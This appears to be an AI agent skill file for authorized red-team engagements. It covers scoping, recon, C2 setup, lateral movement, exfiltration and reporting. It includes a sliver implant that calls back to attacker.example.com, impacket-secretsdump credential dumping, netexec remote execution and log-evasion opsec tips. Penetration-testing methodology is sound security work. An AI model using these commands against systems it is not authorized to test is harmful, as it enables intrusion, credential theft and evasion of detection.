---
name: 16-hacking-ops
description: Full-scope offensive security engagements — scoping, recon, initial access, exploitation, privilege escalation, lateral movement, persistence, exfiltration, cleanup, and reporting. Use for authorized red-team work, CTFs, lab ranges, and internal pentests.
domain: offensive-security
keywords: [hacking, red team, pentest, engagement, c2, lateral movement, exfiltration, opsec, methodology]
mitre: [TA0043, TA0042, TA0001, TA0002, TA0003, TA0004, TA0008, TA0010]
---

# Hacking Operations

Offensive engagements fail for three reasons: unclear scope, noisy tradecraft, and
reports nobody can act on. This skill fixes all three.

## 1. Scope and authorization

Before a single packet leaves the box, capture:

- In-scope CIDRs, domains, cloud accounts, and physical sites.
- Out-of-scope assets (payment processors, third-party SaaS, partner networks).
- Test windows, rate limits, and emergency stop contact.
- Data-handling rules (what may be copied, what must be hashed and discarded).
- Whether social engineering, physical entry, and DoS are permitted.

Write the scope to `engagement/scope.md`. Every command you run must be traceable
to a line in that file. If a target resolves outside scope, stop.

## 2. Kill-chain workflow

| Phase | Goal | Primary tooling |
|---|---|---|
| Recon | Map the attack surface | subfinder, amass, dnsx, httpx, naabu |
| Enumeration | Turn hosts into services and users | nmap, nuclei, feroxbuster, ldapsearch |
| Initial access | One valid foothold | nuclei, sqlmap, hydra, custom exploits |
| Foothold | Stable, low-noise shell | sliver, mythic, ssh -D, ligolo |
| Privilege escalation | Local admin / SYSTEM / root | linpeas, winpeas, sudo -l, potato family |
| Lateral movement | Reach the objective | netexec, impacket, RDP tunnelling |
| Collection | Prove impact | read-only sampling, hashes not plaintext |
| Exfiltration | Controlled, logged transfer | dns exfil only if explicitly allowed |
| Cleanup | Leave no residue | remove tooling, revert config, rotate test creds |
| Reporting | Make it fixable | CVSS + repro + fix + owner |

## 3. Recon discipline

```bash
# Passive first — no packets to the target
subfinder -d target.com -all -silent | anew subs.txt
amass enum -passive -d target.com -o amass.txt

# Resolve and probe
dnsx -l subs.txt -a -resp -o resolved.txt
httpx -l resolved.txt -title -tech-detect -status-code -o live.txt

# Ports on confirmed hosts only
naabu -list resolved.txt -top-ports 1000 -o ports.txt
```

Rules:

- Passive sources before active scanning. Never scan a host you have not seen
  in scope.
- Rate-limit anything internet-facing: `nmap -T2 --max-rate 200`.
- Keep raw output in `engagement/raw/`; never overwrite evidence.

## 4. Initial access

Pick the cheapest path to a foothold:

1. Exposed service with a known CVE — verify with `nuclei -t cves/`.
2. Weak or reused credentials — `hydra` against the specific protocol, never
   against a login you have not confirmed exists.
3. Web vulnerability — SQLi, SSRF, file upload, deserialization, template
   injection, auth bypass.
4. Misconfiguration — exposed `.git`, debug consoles, cloud metadata, default
   installers.
5. Valid credentials from phishing or leak corpora (if in scope).

Always capture the exact request that worked. A finding without a reproducible
request is a rumour.

## 5. Foothold and opsec

```bash
# Encrypted, redirector-fronted C2
sliver > generate --mtls attacker.example.com --os linux --save implant
sliver > mtls --lhost 0.0.0.0 --lport 8888

# Pivot without touching the target's routing table
ssh -D 1080 user@foothold
proxychains4 -f proxychains.conf nmap -sT -Pn 10.0.0.0/24
```

OpSec checklist:

- No plaintext credentials in shell history (`export HISTCONTROL=ignorespace`,
  prefix sensitive commands with a space).
- Living-off-the-land binaries over custom malware where possible.
- One callback domain per engagement; never reuse across clients.
- Timestomp only if the rules of engagement allow it.
- Log every action with UTC timestamps for the report.

## 6. Lateral movement

```bash
netexec smb 10.0.0.0/24 -u user -p 'pass' --shares
netexec winrm 10.0.0.10 -u user -p 'pass' -x whoami
impacket-secretsdump domain/user:pass@10.0.0.10
```

Prefer:
- Kerberos tickets over passwords (less exposure in logs).
- `winrs`/`wmiexec` over `psexec` (fewer service-creation events).
- Named pipes over new listeners.

## 7. Exfiltration

Only with explicit written permission. Otherwise demonstrate impact with a
single small file and document the theoretical channel.

- Chunk and encrypt before transfer.
- Prefer the channel already open (C2) over a new protocol.
- Record byte counts and hashes for the report.

## 8. Reporting

Every finding gets:

```
Title:       Unauthenticated SQL injection in /api/v2/search
Severity:    Critical (CVSS 9.8 AV:N/AC:L/PR:N/UI:N/S:U/C:H/I:H/A:H)
Asset:       api.target.com (10.0.0.12)
Repro:       curl -s 'https://api.target.com/api/v2/search?q=1%27'
             → SQL syntax error, boolean-true returns 42 rows
Impact:      Full read of the customers table (2.1M rows), including password hashes
Fix:         Parameterised queries; add WAF rule 942100 as interim
Owner:       Platform team
```

Also include: executive summary (max 1 page), attack narrative with timestamps,
evidence index, and a remediation roadmap ordered by risk ÷ effort.

## 9. Common failure modes

- Scanning out-of-scope IPs because of a shared CDN — verify with `whois` and
  the provider's published ranges.
- Locking out service accounts with password spraying — check the lockout policy
  first (`net accounts /domain`).
- Leaving shells, cron jobs, or SSH keys behind — cleanup is part of the job.
- Reporting a scanner banner as a vulnerability — always confirm manually.

## 10. Deliverables

```
engagement/
├── scope.md
├── notes/timeline.md
├── raw/                 # tool output, untouched
├── evidence/            # screenshots, request/response pairs
├── findings/*.md        # one file per finding
└── report.md            # client-facing
```
